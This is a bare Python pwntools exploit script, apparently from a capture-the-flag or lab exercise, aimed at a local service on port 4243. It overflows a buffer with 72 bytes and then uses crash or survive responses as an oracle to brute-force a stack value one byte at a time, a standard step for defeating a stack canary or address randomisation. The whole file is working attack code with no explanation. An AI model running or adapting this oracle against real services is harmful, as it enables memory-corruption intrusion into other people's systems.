#!/usr/bin/env python3
from pwn import *
context.log_level="error"
H,P,OFF="127.0.0.1",4243,72
PROMPT=b"gotten into: "; RECV=b"Input received"
def oracle(suffix):
    try: r=remote(H,P)
    except: return "NOCONN"
    try:
        r.recvuntil(PROMPT, timeout=3)
        r.send(b"A"*OFF+suffix)
        r.recvuntil(RECV, timeout=3)
        r.recvuntil(PROMPT, timeout=3)
        return "ALIVE"
    except EOFError: return "CRASH"
    except PwnlibException: return "HANG"
    except Exception: return "ERR"
    finally:
        try: r.close()
        except: pass
known=bytes([0x00,0xcd,0xf9])
for pos in range(3,8):
    cands=[X for X in range(256) if oracle(known+bytes([X]))=="ALIVE"]
    print("byte%d ALIVE: %s"%(pos,[hex(c) for c in cands])); sys.stdout.flush()
    if len(cands)==0:
        print("  -> 0 alive; high bytes done (b%d..=0x00). "%pos); break
    # prefer canonical: for high positions pick the plausible one
    known+=bytes([cands[0]])
    print("  known: 0x"+known[::-1].hex()); sys.stdout.flush()
print("RECOVERED (low%d): 0x%s"%(len(known)*8, known[::-1].hex())); sys.stdout.flush()
